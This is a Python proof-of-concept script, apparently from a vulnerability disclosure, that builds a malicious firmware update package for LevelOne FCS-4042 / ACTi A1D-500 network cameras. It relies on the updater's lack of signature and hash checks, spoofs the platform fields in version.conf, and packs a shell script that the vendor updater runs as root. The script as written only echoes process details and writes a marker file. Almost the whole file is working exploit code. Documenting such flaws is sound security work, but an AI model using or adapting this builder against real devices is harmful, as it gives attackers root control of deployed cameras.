#!/usr/bin/env python3
"""Build an attacker-crafted update package for the LevelOne FCS-4042 / ACTi A1D-500 updater.

The vendor /etc/init.d/firmware only requires: a gzip-compressed tar that decodes, a version.conf
whose platform fields ('A1D','500','V6') match the running firmware on the web-upload path
(skipped on the auto-upgrade path), a member named bootpImage.ub and - optionally - the script
fw_upg_patch/fw_upg_patch.sh, which the updater chmods to 755 and executes as root.

usage: build_evil_pkg.py <out.tgz> [marker-name]
"""
import io, sys, tarfile, hashlib, time

out = sys.argv[1]
marker = sys.argv[2] if len(sys.argv) > 2 else "PWNED_BY_EVIL_PKG"

def add(tf, name, data, mode=0o644, mtime=None):
    ti = tarfile.TarInfo(name)
    ti.size, ti.mode, ti.mtime = len(data), mode, int(mtime if mtime is not None else time.time())
    ti.uid = ti.gid = 0
    ti.uname = ti.gname = "attacker"
    tf.addfile(ti, io.BytesIO(data))

image = b"ATTACKER-CONTROLLED bootpImage.ub - not an ACTi/LevelOne image, no signature, no hash\n"
payload = ("#!/bin/sh\n"
           "# runs as root from /etc/init.d/firmware:112 right after the image is written to flash\n"
           "echo \"[PAYLOAD] attacker-supplied fw_upg_patch.sh is executing: uid=$(id -u) euid=$(id -u) cwd=$PWD\"\n"
           "echo \"[PAYLOAD] started by parent pid $PPID: $(tr '\\0' ' ' < /proc/$PPID/cmdline)\"\n"
           "echo owned > /var/run/%s\n" % marker).encode()

with tarfile.open(out, "w:gz") as tf:
    add(tf, "bootpImage.ub", image)
    # platform fields of the running firmware; the version numbers are irrelevant (no anti-rollback)
    add(tf, "version.conf", b"FIRMWARE_VERSION='A1D-500-V6.00.00-PWN'\n")
    d = tarfile.TarInfo("fw_upg_patch"); d.type, d.mode, d.mtime = tarfile.DIRTYPE, 0o775, int(time.time())
    tf.addfile(d)
    add(tf, "fw_upg_patch/fw_upg_patch.sh", payload, 0o755)

print("wrote", out, hashlib.sha256(open(out, "rb").read()).hexdigest())
